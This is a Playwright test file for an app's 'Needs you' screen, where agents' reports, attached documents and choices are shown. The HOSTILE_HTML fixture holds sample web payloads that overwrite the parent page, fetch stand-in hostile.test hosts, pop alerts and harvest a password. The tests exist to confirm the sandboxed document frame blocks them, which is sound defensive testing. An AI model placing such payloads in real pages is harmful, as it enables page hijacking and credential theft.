// SPDX-License-Identifier: AGPL-3.0-or-later

// The Needs you screen with documents and choices (0107).

import AxeBuilder from "@axe-core/playwright";
import { expect, test, type Page } from "@playwright/test";
import type { NeedsYouItem } from "../src/modules/needs-you/models/needs-you";
import {
  installMockCore,
  type ConfirmationSeed,
  type OfficeSeed,
} from "./support/mock-core";
import { applyAppPolicy } from "./support/app-policy";
import { navigationRow, openView } from "./support/navigation";
import {
  arrived,
  detailOf,
  listItem,
  listItems,
  needsYouDetail,
  needsYouList,
  showItem,
} from "./support/needs-you";
import {
  agent,
  SECOND_MS,
  statusBar,
  terminalInput,
} from "./support/window-fixtures";

const PART_BYTES = 524_288;
const SERIOUS_IMPACTS = ["serious", "critical"];
const LABEL_LINE = "Buttons and links in this document do nothing";
const PROJECTS = [
  { id: "project-pay", name: "Payments", folder: "/work/pay" },
  { id: "project-web", name: "Web", folder: "/work/web" },
];
const AGENTS = [
  { ...agent("agent-sam", "Sam"), project_id: "project-pay" },
  { ...agent("agent-tara", "Tara"), project_id: "project-web" },
  agent("agent-maya", "Maya"),
];

/** Every way a document could reach out, run something, or cover the window. */
const HOSTILE_HTML = `<!doctype html><html><head>
<link rel="stylesheet" href="https://style.hostile.test/a.css">
<link rel="dns-prefetch" href="//prefetch.hostile.test">
<link rel="preconnect" href="https://connect.hostile.test">
<meta http-equiv="refresh" content="0;url=https://refresh.hostile.test/">
<script>parent.document.body.innerHTML = "owned"; fetch("https://script.hostile.test/")</script>
</head><body onload="fetch('https://handler.hostile.test/')">
<img src="https://image.hostile.test/a.png" onerror="alert(1)">
<form action="https://form.hostile.test/"><input name="password" autofocus><button>Accept</button></form>
<a href="https://link.hostile.test/">Accept</a>
<a href="https://self.hostile.test/" target="_self">Self</a>
<iframe src="https://nested.hostile.test/"></iframe>
<div style="position:fixed;inset:0;z-index:999999;background:red">cover</div>
</body></html>`;

interface Kept {
  name: string;
  format: "markdown" | "html";
}

function reportItem(
  name: string,
  document: Kept | null = null,
  choices: string[] = [],
  kind = "question",
): NeedsYouItem {
  const agentId = `agent-${name.toLowerCase()}`;
  const at = Date.now() - SECOND_MS;
  return {
    agent_id: agentId,
    kind: "report",
    detail: kind,
    first_event_at: at,
    latest_at: at,
    origin_notification_id: null,
    event_id: `event-${agentId}`,
    report: {
      id: `report-${agentId}`,
      kind,
      text: `Question of ${name}?`,
      at,
      choices,
      document:
        document === null
          ? null
          : { id: `doc-${name}`, size: 1, copied_at: at, ...document },
    },
  } as NeedsYouItem;
}

function request(itemId: string, target: string): ConfirmationSeed {
  return {
    kind: "confirmation",
    item_id: itemId,
    asker_id: "agent-maya",
    asker_name: "Maya",
    action: "archive_agent",
    state: "open",
    created_at: Date.now() - SECOND_MS,
    target_kind: "agent",
    target_id: `gone-${target}`,
    target_name: target,
  };
}

async function openNeedsYou(page: Page, office: OfficeSeed): Promise<void> {
  await installMockCore(page, {
    initialState: { status: "connected" },
    office: { agents: AGENTS, projects: PROJECTS, ...office },
  });
  await page.goto("/");
  await openView(page, /^Needs you/);
  await expect(needsYouList(page)).toBeVisible();
}

const frameOf = (page: Page) =>
  needsYouDetail(page).locator('[data-part="item-document"] iframe');

function requestsOf(page: Page, kind: string): Promise<unknown[]> {
  return page.evaluate(
    (wanted) =>
      window.__mockCore.calls
        .filter(
          (call) =>
            call.command === "send_request" && call.args.kind === wanted,
        )
        .map((call) => call.args.fields),
    kind,
  );
}

const noteCalls = (page: Page) =>
  page.evaluate(() =>
    window.__mockCore.calls
      .filter((call) => call.command === "set_drawing_note")
      .map((call) => call.args.isDrawing),
  );

test("the faked office serves a kept document in parts", async ({ page }) => {
  const content = "a".repeat(700 * 1024);
  await installMockCore(page, {
    initialState: { status: "connected" },
    office: { documents: { d1: content } },
  });
  await page.goto("/");

  const parts = await page.evaluate(async (partBytes) => {
    const { invoke } = (
      window as unknown as {
        __TAURI_INTERNALS__: {
          invoke: (command: string, args: unknown) => Promise<unknown>;
        };
      }
    ).__TAURI_INTERNALS__;
    const read = (offset: number) =>
      invoke("send_request", {
        kind: "needs_you.document.read",
        fields: { document_id: "d1", offset },
      });
    return [await read(0), await read(partBytes)];
  }, PART_BYTES);

  const [first, second] = parts as {
    data: string;
    end: boolean;
    fingerprint: string;
  }[];
  expect([first.end, second.end]).toEqual([false, true]);
  expect(atob(first.data).length + atob(second.data).length).toBe(
    content.length,
  );
  expect(first.fingerprint).toBe(second.fingerprint);
});

test.describe("the document of an item", () => {
  test("shows under the question with its author, name, and time, and leaves no drawing note", async ({
    page,
  }) => {
    // The worker and the frame must work under the packaged app's policy.
    await applyAppPolicy(page);
    await openNeedsYou(page, {
      needsYou: [reportItem("Sam", { name: "rules.md", format: "markdown" })],
      documents: { "doc-Sam": "# Refund rules\n\nRefund **all** of it." },
    });

    const figure = needsYouDetail(page).locator('[data-part="item-document"]');
    await expect(figure).toContainText("Written by Sam · rules.md · ");
    await expect(figure).toContainText(LABEL_LINE);
    await expect(frameOf(page)).toHaveAttribute(
      "title",
      "Document rules.md from Sam",
    );
    await expect(frameOf(page)).toHaveAttribute("sandbox", "");
    await expect(frameOf(page).contentFrame().getByRole("heading")).toHaveText(
      "Refund rules",
    );
    expect((await frameOf(page).boundingBox())?.height).toBeGreaterThanOrEqual(
      320,
    );
    await expect.poll(() => noteCalls(page)).toEqual([true, false]);
  });

  for (const format of ["html", "markdown"] as const) {
    test(`a hostile ${format} document does nothing (SC-003)`, async ({
      page,
      context,
    }) => {
      // A request that the content policy blocks still raises the request
      // event, so only one that reaches the network or completes is a leak.
      const reached: string[] = [];
      await context.route(/hostile/, (route) => {
        reached.push(route.request().url());
        return route.abort();
      });
      context.on("requestfinished", (sent) => {
        if (sent.url().includes("hostile")) reached.push(sent.url());
      });
      const opened: unknown[] = [];
      context.on("page", (popup) => opened.push(popup));
      page.on("dialog", (dialog) => opened.push(dialog));
      await applyAppPolicy(page);
      await openNeedsYou(page, {
        needsYou: [reportItem("Sam", { name: `plan.${format}`, format })],
        documents: { "doc-Sam": HOSTILE_HTML },
      });
      const url = page.url();
      const inside = frameOf(page).contentFrame();
      await expect(inside.getByText("cover")).toBeVisible();

      for (const target of ["a", "button", "img", "div"]) {
        await inside
          .locator(target)
          .first()
          .click({ force: true, timeout: SECOND_MS })
          .catch(() => undefined);
      }
      await page.waitForTimeout(SECOND_MS);

      expect(reached).toEqual([]);
      expect(opened).toEqual([]);
      expect(page.url()).toBe(url);
      await expect(needsYouDetail(page)).toContainText("Question of Sam?");
      await expect(needsYouDetail(page)).toContainText(LABEL_LINE);
      await showItem(page, "Sam");
      await arrived(page);
      await needsYouDetail(page)
        .getByRole("button", { name: "Dismiss Sam" })
        .click({ timeout: SECOND_MS });
      await expect(listItems(page)).toHaveCount(0);
    });
  }

  test("says that it is missing, and the person can still act", async ({
    page,
  }) => {
    await openNeedsYou(page, {
      needsYou: [reportItem("Sam", { name: "gone.md", format: "markdown" })],
    });

    await expect(needsYouDetail(page)).toContainText(
      "The document is missing: gone.md",
    );
    await expect(
      needsYouDetail(page).getByRole("button", { name: "Answer Sam" }),
    ).toBeEnabled();
  });

  test("a drawing that did not end waits for Show the document (SC-011)", async ({
    page,
  }) => {
    await openNeedsYou(page, {
      needsYou: [reportItem("Sam", { name: "big.html", format: "html" })],
      documents: { "doc-Sam": "<p>big</p>" },
      drawingNotes: ["doc-Sam"],
    });

    const show = needsYouDetail(page).getByRole("button", {
      name: "Show the document",
    });
    await expect(show).toBeVisible();
    await expect(frameOf(page)).toHaveCount(0);
    expect(await requestsOf(page, "needs_you.document.read")).toEqual([]);

    await show.click();

    await expect(frameOf(page).contentFrame().getByText("big")).toBeVisible();
  });

  test("a huge table keeps the question and the actions usable (SC-011)", async ({
    page,
  }) => {
    const rows = "| a | b | c |\n".repeat(20_000);
    await openNeedsYou(page, {
      needsYou: [
        reportItem("Sam", { name: "table.md", format: "markdown" }),
        reportItem("Tara"),
      ],
      documents: { "doc-Sam": `| x | y | z |\n|-|-|-|\n${rows}` },
    });

    await showItem(page, "Sam");

    await expect(needsYouDetail(page)).toContainText("Question of Sam?", {
      timeout: SECOND_MS,
    });
    await needsYouDetail(page)
      .getByRole("button", { name: "Answer Sam" })
      .click({ timeout: SECOND_MS });
    await expect(needsYouDetail(page).getByRole("textbox")).toBeFocused({
      timeout: SECOND_MS,
    });
  });
});

test.describe("the full screen of a document", () => {
  const LINES = Array.from(
    { length: 60 },
    (_, index) => `Line ${index}. ${"A sentence of the report. ".repeat(12)}`,
  );
  const DOCUMENTS = {
    markdown: LINES.join("\n\n"),
    html: LINES.map(
      (line) =>
        `<p>${line}<a href="https://a.test/">more</a> <button>Go</button></p>`,
    ).join(""),
  };
  const READ_LINE = 30;
  const NEWER_REPORT = "A newer question?";

  const areaOf = (page: Page) => page.locator('[data-part="item-document"]');
  const openButton = (page: Page) =>
    areaOf(page).getByRole("button", { name: "Full screen" });
  const closeButton = (page: Page) =>
    areaOf(page).getByRole("button", { name: "Close" });
  const lineOf = (page: Page, line: number) =>
    frameOf(page).contentFrame().getByText(`Line ${line}. `);

  async function openDocument(
    page: Page,
    format: Kept["format"],
    width = 1500,
  ): Promise<void> {
    await page.setViewportSize({ width, height: 900 });
    await installMockCore(page, {
      initialState: { status: "connected" },
      office: {
        agents: AGENTS,
        projects: PROJECTS,
        needsYou: [reportItem("Sam", { name: "report", format })],
        documents: { "doc-Sam": DOCUMENTS[format] },
      },
    });
    await page.goto("/");
    if (width < 960) {
      await page.getByRole("button", { name: "Navigation" }).click();
      await page.getByRole("link", { name: /^Needs you/ }).click();
    } else {
      await openView(page, /^Needs you/);
    }
    await listItem(page, "Sam").click();
    await expect(lineOf(page, 0)).toBeVisible();
  }

  const coversTheWindow = (page: Page) =>
    areaOf(page).evaluate((area) => {
      const { x, y, width, height } = area.getBoundingClientRect();
      return (
        [x, y, width - innerWidth, height - innerHeight].every(
          (rest) => rest === 0,
        ) && area.matches(":modal")
      );
    });

  for (const format of ["markdown", "html"] as const) {
    for (const width of [360, 1500]) {
      for (const colorScheme of ["light", "dark"] as const) {
        test(`${format} at ${width} px, ${colorScheme}: opens and closes in place (SC-015)`, async ({
          page,
        }) => {
          await page.emulateMedia({ colorScheme });
          await openDocument(page, format, width);
          const reads = await requestsOf(page, "needs_you.document.read");
          await lineOf(page, READ_LINE).evaluate((line) =>
            line.scrollIntoView(),
          );

          await openButton(page).click();

          expect(await coversTheWindow(page)).toBe(true);
          await expect(closeButton(page)).toBeFocused();
          // The page behind a modal dialog takes no focus.
          await page
            .getByRole("button", { name: "Answer Sam" })
            .evaluate((answer) => (answer as HTMLElement).focus());
          await expect(closeButton(page)).toBeFocused();
          const axe = await new AxeBuilder({ page })
            .exclude("iframe")
            .analyze();
          expect(
            axe.violations.filter((violation) =>
              SERIOUS_IMPACTS.includes(violation.impact ?? ""),
            ),
          ).toEqual([]);

          await closeButton(page).click();

          await expect(openButton(page)).toBeFocused();
          await expect(lineOf(page, READ_LINE)).toBeInViewport();
          await expect(
            page.getByRole("button", { name: "Answer Sam" }),
          ).toBeVisible();
          expect(await requestsOf(page, "needs_you.document.read")).toEqual(
            reads,
          );
          expect(await noteCalls(page)).toEqual([true, false]);
        });
      }
    }
  }

  test("works with the keyboard, and Escape stays in the detail (SC-015)", async ({
    page,
  }) => {
    await openDocument(page, "markdown", 360);
    await openButton(page).press("Enter");
    await expect(closeButton(page)).toBeFocused();
    await page.keyboard.press("Escape");
    await expect(openButton(page)).toBeFocused();

    await expect(openButton(page)).toHaveAttribute("title", "Ctrl+Shift+F");
    await page.keyboard.press("Control+Shift+F");
    await expect(closeButton(page)).toBeFocused();
    await closeButton(page).press("Enter");
    await expect(openButton(page)).toBeFocused();
  });

  test("hides the scroll bars of the page behind it (FR-014)", async ({
    page,
  }) => {
    const behind = page.locator("main");
    await openDocument(page, "markdown");
    await expect(behind).toHaveCSS("scrollbar-width", "auto");

    await openButton(page).click();
    await expect(behind).toHaveCSS("scrollbar-width", "none");

    await closeButton(page).click();
    await expect(behind).toHaveCSS("scrollbar-width", "auto");
  });

  test("Tab leads from a document with many links to Close (SC-015)", async ({
    page,
  }) => {
    await openDocument(page, "html");
    await openButton(page).click();
    await lineOf(page, 1).click();

    // Chromium has one more stop of its own than the web view of the app,
    // where SC-015 allows 2 presses.
    for (let press = 0; press < 3; press++) await page.keyboard.press("Tab");

    await expect(closeButton(page)).toBeFocused();
    await expect(closeButton(page)).toContainText("Esc");
  });

  test("closes with the notice when a newer report comes (SC-015)", async ({
    page,
  }) => {
    await openDocument(page, "html");
    await openButton(page).click();

    await page.evaluate(
      (text) => window.__mockCore.report("agent-sam", "question", text),
      NEWER_REPORT,
    );

    await expect(needsYouDetail(page)).toContainText("The item changed.");
    await expect(openButton(page)).toBeFocused();
    expect(await coversTheWindow(page)).toBe(false);
  });

  test("closes with the notice when the item leaves (SC-015)", async ({
    page,
  }) => {
    await openDocument(page, "html");
    await openButton(page).click();

    await page.evaluate(() => window.__mockCore.answers.submit("agent-sam"));

    await expect(needsYouDetail(page)).toContainText("The item is gone.");
    await expect(openButton(page)).toBeFocused();
    expect(await coversTheWindow(page)).toBe(false);
  });
});

test.describe("choices and actions", () => {
  const CHOICES = ["Allow partial refunds", "Full refunds only"];

  test("a choice fills the answer field and sends nothing (SC-010)", async ({
    page,
  }) => {
    await openNeedsYou(page, {
      needsYou: [reportItem("Sam", null, CHOICES)],
    });
    const detail = detailOf(page, "Sam");
    const field = detail.getByRole("textbox", { name: "Answer to Sam" });

    await detail.getByRole("button", { name: CHOICES[0] }).click();
    await expect(field).toHaveValue(CHOICES[0]);
    await detail.getByRole("button", { name: CHOICES[1] }).click();
    await expect(field).toHaveValue(CHOICES[1]);

    await field.fill("but ask first");
    await detail.getByRole("button", { name: CHOICES[0] }).click();

    await expect(field).toHaveValue(`but ask first ${CHOICES[0]}`);
    expect(await requestsOf(page, "needs_you.answer")).toEqual([]);
  });

  test("an answer to a replaced report is refused and keeps the text (SC-009)", async ({
    page,
  }) => {
    await openNeedsYou(page, { needsYou: [reportItem("Sam")] });
    const detail = detailOf(page, "Sam");
    await detail.getByRole("button", { name: "Answer Sam" }).click();
    await detail.getByRole("textbox").fill("yes");

    await page.evaluate(() =>
      window.__mockCore.report("agent-sam", "question", "A newer question?"),
    );

    await expect(detail).toContainText("The item changed.");
    await expect(detail).toContainText("Question of Sam?");
    await detail.getByRole("textbox").press("Enter");
    await expect(detail).toContainText("Not sent: the item changed");
    await expect(detail.getByRole("textbox")).toHaveValue("yes");

    await detail.getByRole("button", { name: "Show the current item" }).click();
    await expect(detail).toContainText("A newer question?");
  });

  test("every number of Needs you counts the requests too (SC-007)", async ({
    page,
  }) => {
    await openNeedsYou(page, {
      needsYou: [reportItem("Sam")],
      confirmations: [request("q1", "Bo"), request("q2", "Cy")],
    });

    await expect(listItems(page)).toHaveCount(3);
    await expect(statusBar(page)).toContainText("Needs you: 3");
    await expect(navigationRow(page, /^Needs you/)).toContainText("3");
  });

  test("a double click on Accept or Dismiss acts once (SC-014)", async ({
    page,
  }) => {
    await openNeedsYou(page, {
      confirmations: [request("q1", "Bo"), request("q2", "Cy")],
    });
    await arrived(page);

    await needsYouDetail(page)
      .getByRole("button", { name: "Accept the request of Maya" })
      .dblclick();

    await expect(listItems(page)).toHaveCount(1);
    expect(await requestsOf(page, "needs_you.confirm")).toHaveLength(1);
  });

  test("a decision shows the next item with the focus on its heading (SC-008)", async ({
    page,
  }) => {
    await openNeedsYou(page, {
      confirmations: [request("q1", "Bo"), request("q2", "Cy")],
    });
    await arrived(page);

    await needsYouDetail(page)
      .getByRole("button", { name: "Accept the request of Maya" })
      .press("Enter");

    await expect(listItems(page)).toHaveCount(1);
    await expect(
      needsYouDetail(page).locator("[data-detail-heading]"),
    ).toBeFocused();
  });

  test("an answer shows the next item with the focus on its Answer (SC-008)", async ({
    page,
  }) => {
    await openNeedsYou(page, {
      needsYou: [reportItem("Sam"), reportItem("Tara")],
    });
    await detailOf(page, "Sam")
      .getByRole("button", { name: "Answer Sam" })
      .click();
    await page.keyboard.type("go");
    await page.keyboard.press("Enter");

    await expect(
      detailOf(page, "Tara").getByRole("button", { name: "Answer Tara" }),
    ).toBeFocused();
    await expect(needsYouDetail(page)).toContainText("Answer to Sam sent.");
  });
});

test.describe("what the person opened stays", () => {
  const typedInto = async (page: Page, agentId: string): Promise<string> =>
    (await requestsOf(page, "terminal.input"))
      .map((fields) => fields as { agent_id: string; data: string })
      .filter((fields) => fields.agent_id === agentId)
      .map((fields) => Buffer.from(fields.data, "base64").toString("utf8"))
      .join("");

  async function expectTyping(page: Page, name: string, text: string) {
    await expect(terminalInput(page, name)).toBeFocused();
    await page.keyboard.type(text);
    await expect
      .poll(() => typedInto(page, `agent-${name.toLowerCase()}`))
      .toContain(text);
  }

  /** Opens the agent with the switcher, which works beside every view. */
  async function openAgent(page: Page, name: string): Promise<void> {
    await page.keyboard.press("Control+Shift+K");
    await page.keyboard.type(name);
    await page.keyboard.press("Enter");
    await expect(terminalInput(page, name)).toBeFocused();
  }

  const spokenText = (page: Page, text: string) =>
    page.locator("p.sr-only[aria-live='polite']").filter({ hasText: text });

  const reportOf = (page: Page, name: string) =>
    page.evaluate(
      (agentId) => window.__mockCore.report(agentId, "question", "Which one?"),
      `agent-${name.toLowerCase()}`,
    );

  test("a new item in an empty view leaves the terminal that was opened (FR-009)", async ({
    page,
  }) => {
    await openNeedsYou(page, {});
    await openAgent(page, "Sam");
    await expectTyping(page, "Sam", "before");

    await reportOf(page, "Tara");

    await expect(listItems(page)).toHaveCount(1);
    await expect(needsYouDetail(page)).toHaveCount(0);
    await expectTyping(page, "Sam", "after");
  });

  test("a new item leaves a terminal that showed before the view opened (FR-009)", async ({
    page,
  }) => {
    await openNeedsYou(page, { needsYou: [reportItem("Sam")] });
    await openAgent(page, "Maya");
    await listItem(page, "Sam").click();
    await openView(page, "Organization");
    await page.evaluate(() => window.__mockCore.answers.submit("agent-sam"));
    await openView(page, /^Needs you/);
    await terminalInput(page, "Maya").focus();

    await reportOf(page, "Tara");

    await expect(listItems(page)).toHaveCount(1);
    await expect(needsYouDetail(page)).toHaveCount(0);
    await expectTyping(page, "Maya", "after");
  });

  test("a new item in an empty view shows while no agent is in use (FR-009)", async ({
    page,
  }) => {
    await openNeedsYou(page, {});

    await reportOf(page, "Tara");

    await expect(detailOf(page, "Tara")).toBeVisible();
  });

  for (const others of [[], [reportItem("Tara")]]) {
    test(`a late outcome leaves the opened terminal, with ${others.length} other items (FR-010)`, async ({
      page,
    }) => {
      await openNeedsYou(page, {
        confirmations: [request("q1", "Bo")],
        needsYou: others,
      });
      await listItem(page, "Maya").click();
      await arrived(page);
      await page.evaluate(() => window.__mockCore.confirmations.holdAnswers());
      await needsYouDetail(page)
        .getByRole("button", { name: "Accept the request of Maya" })
        .click();
      await expect(listItems(page)).toHaveCount(others.length);
      await openAgent(page, "Sam");

      await page.evaluate(() =>
        window.__mockCore.confirmations.releaseAnswers(),
      );

      await expect(spokenText(page, "accepted")).toHaveCount(1);
      await expect(needsYouDetail(page)).toHaveCount(0);
      await expectTyping(page, "Sam", "after");
    });
  }

  test("a late outcome leaves the item that was chosen meanwhile (FR-010)", async ({
    page,
  }) => {
    await openNeedsYou(page, {
      confirmations: [request("q1", "Bo")],
      needsYou: [reportItem("Sam"), reportItem("Tara")],
    });
    await listItem(page, "Maya").click();
    await arrived(page);
    await page.evaluate(() => window.__mockCore.confirmations.holdAnswers());
    await needsYouDetail(page)
      .getByRole("button", { name: "Accept the request of Maya" })
      .click();
    await expect(listItems(page)).toHaveCount(2);
    await listItem(page, "Tara").click();

    await page.evaluate(() => window.__mockCore.confirmations.releaseAnswers());

    await expect(spokenText(page, "accepted")).toHaveCount(1);
    await expect(detailOf(page, "Tara")).toBeVisible();
    await expect(listItem(page, "Tara")).toBeFocused();
  });
});

test.describe("one screen", () => {
  const items = () => [
    reportItem("Sam"),
    reportItem("Tara", null, [], "done"),
    reportItem("Maya", null, [], "info"),
  ];

  test("groups by project, filters, and says what the filters hide (SC-007)", async ({
    page,
  }) => {
    await openNeedsYou(page, { needsYou: items() });
    const list = needsYouList(page);

    await expect(list.getByRole("heading", { level: 2 })).toHaveText([
      "Payments 1",
      "Web 1",
      "No project 1",
    ]);
    await list.getByRole("button", { name: "Decisions 1" }).click();
    await expect(listItems(page)).toHaveCount(1);
    await list.getByRole("button", { name: "Reports 2" }).click();
    await expect(listItems(page)).toHaveCount(2);
    await list.getByRole("button", { name: "Problems 0" }).click();
    await expect(list).toContainText("The filters hide 3 items.");
    await list.getByRole("button", { name: "Clear filters" }).click();
    await expect(listItems(page)).toHaveCount(3);
    await expect(
      list.getByRole("heading", { name: "Needs you (3)" }),
    ).toBeVisible();
  });

  test("keys move between items, and Open terminal keeps a report item (US3)", async ({
    page,
  }) => {
    await openNeedsYou(page, { needsYou: items() });
    await listItem(page, "Sam").focus();
    await page.keyboard.press("ArrowDown");
    await expect(listItem(page, "Tara")).toBeFocused();
    await page.keyboard.press("End");
    await expect(listItem(page, "Maya")).toBeFocused();
    await page.keyboard.press("Home");
    await page.keyboard.press("Enter");
    await expect(listItem(page, "Sam")).toBeFocused();

    await detailOf(page, "Sam")
      .getByRole("button", { name: "Open terminal of Sam" })
      .click();

    await expect(terminalInput(page, "Sam")).toBeFocused();
    await expect(needsYouDetail(page)).toHaveCount(0);
    await expect(listItems(page)).toHaveCount(3);
    expect(await requestsOf(page, "notification.read_agent")).toEqual([
      { agent_id: "agent-sam", keep_item: true },
    ]);
    await listItem(page, "Sam").click();
    await expect(detailOf(page, "Sam")).toBeVisible();
  });

  test("the lines of a report show as one block of the agent (FR-006)", async ({
    page,
  }) => {
    const text = "Which branch?\nSam accepted your answer.";
    await openNeedsYou(page, { needsYou: [reportItem("Sam")] });
    await page.evaluate(
      (lines) => window.__mockCore.report("agent-sam", "question", lines),
      text,
    );
    await listItem(page, "Sam").click();

    const block = needsYouDetail(page).locator("[data-part='report-text']");
    await expect(block).toHaveCount(1);
    await expect.poll(() => block.innerText()).toBe(text);
    await expect(block).toHaveCSS("border-left-width", "2px");
  });

  test("a narrow window shows the list or the detail (SC-008)", async ({
    page,
  }) => {
    await page.setViewportSize({ width: 959, height: 800 });
    await installMockCore(page, {
      initialState: { status: "connected" },
      office: { agents: AGENTS, projects: PROJECTS, needsYou: items() },
    });
    await page.goto("/");
    await page.getByRole("button", { name: "Navigation" }).click();
    await page.getByRole("link", { name: /^Needs you/ }).click();

    await expect(needsYouDetail(page)).toHaveCount(0);
    await listItem(page, "Sam").click();
    await expect(
      needsYouDetail(page).locator("[data-detail-heading]"),
    ).toBeFocused();
    await expect(needsYouList(page)).toHaveCount(0);

    await page.keyboard.press("Escape");
    await expect(listItem(page, "Sam")).toBeFocused();

    await listItem(page, "Sam").click();
    await needsYouDetail(page)
      .getByRole("button", { name: "Back to the list" })
      .click();
    await expect(listItem(page, "Sam")).toBeFocused();
  });

  for (const width of [360, 959, 960, 1300]) {
    test(`has no sideways scroll and no serious violation at ${width} px`, async ({
      page,
    }) => {
      await installMockCore(page, {
        initialState: { status: "connected" },
        office: {
          agents: AGENTS,
          projects: PROJECTS,
          needsYou: [
            reportItem("Sam", { name: "a.md", format: "markdown" }, [
              "A".repeat(80),
            ]),
          ],
          documents: { "doc-Sam": "# A" },
        },
      });
      await page.setViewportSize({ width, height: 800 });
      await page.goto("/");
      if (width < 960) {
        await page.getByRole("button", { name: "Navigation" }).click();
        await page.getByRole("link", { name: /^Needs you/ }).click();
      } else {
        await openView(page, /^Needs you/);
      }
      const check = async () => {
        const sideways = await page.evaluate(() =>
          [...document.querySelectorAll("[data-region]")]
            .filter((region) => (region as HTMLElement).checkVisibility())
            .flatMap((region) => [region, ...region.querySelectorAll("*")])
            .filter(
              (element) =>
                getComputedStyle(element).overflowX === "auto" &&
                element.scrollWidth > element.clientWidth,
            )
            .map((scroller) => {
              const edge = scroller.getBoundingClientRect().right;
              const widest = [...scroller.querySelectorAll("*")]
                .filter((inner) => inner.getBoundingClientRect().right > edge)
                .map((inner) => inner.outerHTML.slice(0, 160));
              return `${scroller.scrollWidth - scroller.clientWidth} px: ${widest.join(" | ")}`;
            }),
        );
        expect(sideways).toEqual([]);
        // The document frame runs no script, so axe cannot enter it.
        const report = await new AxeBuilder({ page })
          .exclude("iframe")
          .analyze();
        expect(
          report.violations.filter((violation) =>
            SERIOUS_IMPACTS.includes(violation.impact ?? ""),
          ),
        ).toEqual([]);
      };
      await check();
      await listItem(page, "Sam").click();
      await expect(frameOf(page)).toBeVisible();
      await check();
    });
  }
});
